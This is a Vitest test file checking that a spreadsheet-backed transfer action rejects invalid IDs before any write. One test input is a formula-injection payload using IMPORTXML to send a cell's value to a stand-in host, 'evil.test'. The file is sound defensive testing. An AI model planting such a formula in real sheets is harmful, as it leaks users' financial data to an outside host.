import { beforeEach, describe, expect, it, vi } from "vitest";

vi.mock("next/cache", () => ({ revalidatePath: vi.fn() }));
vi.mock("@/lib/supabase/server", () => ({
  getSession: vi.fn(async () => ({
    status: "ok",
    user: { id: "u1", email: "bendahara@example.com", role: "bendahara" },
  })),
}));
vi.mock("@/lib/server/sheets", () => ({
  getSheetServiceDeps: vi.fn(() => ({ marker: "deps" })),
}));
vi.mock("@/lib/sheets/service", () => ({
  createTransfer: vi.fn(async () => {
    throw new Error("service should not be called with a bad ID");
  }),
}));

import { getSheetServiceDeps } from "@/lib/server/sheets";
import { createTransfer } from "@/lib/sheets/service";
import { createTransferAction } from "@/app/actions/transfers";
import { IDLE_STATE } from "@/lib/server/action-result";

const depsMock = vi.mocked(getSheetServiceDeps);
const serviceMock = vi.mocked(createTransfer);

function transferForm(outId: string, inId: string): FormData {
  const data = new FormData();
  data.set("outId", outId);
  data.set("inId", inId);
  data.set("sourceBookId", "b1");
  data.set("destinationBookId", "b2");
  data.set("date", "2026-12-02");
  data.set("description", "Tes");
  data.set("amount", "1000");
  return data;
}

const VALID = "6f1b6f5e-4d3c-4b2a-9c8d-1e2f3a4b5c6d";

describe("transfer IDs are validated before any write (N1)", () => {
  beforeEach(() => {
    depsMock.mockClear();
    serviceMock.mockClear();
  });

  it("rejects a formula in outId", async () => {
    const state = await createTransferAction(
      IDLE_STATE,
      transferForm('=IMPORTXML("http://evil.test/x?d="&E4)', VALID),
    );
    expect(state.status).toBe("error");
    expect(state.message).toMatch(/ID transfer tidak valid/);
    expect(depsMock).not.toHaveBeenCalled();
    expect(serviceMock).not.toHaveBeenCalled();
  });

  it("rejects a formula in inId", async () => {
    const state = await createTransferAction(
      IDLE_STATE,
      transferForm(VALID, "=1+1"),
    );
    expect(state.status).toBe("error");
    expect(state.message).toMatch(/ID transfer tidak valid/);
    expect(serviceMock).not.toHaveBeenCalled();
  });

  it("rejects an empty ID", async () => {
    const state = await createTransferAction(IDLE_STATE, transferForm("", ""));
    expect(state.status).toBe("error");
    expect(serviceMock).not.toHaveBeenCalled();
  });

  it("lets a pair of valid uuids through to the service", async () => {
    const other = "0a1b2c3d-4e5f-4a6b-8c7d-9e0f1a2b3c4d";
    const state = await createTransferAction(
      IDLE_STATE,
      transferForm(VALID, other),
    );
    expect(serviceMock).toHaveBeenCalledTimes(1);
    // The mocked service throws, so the action maps it to a generic error.
    expect(state.status).toBe("error");
    expect(state.message).not.toMatch(/ID transfer tidak valid/);
  });
});
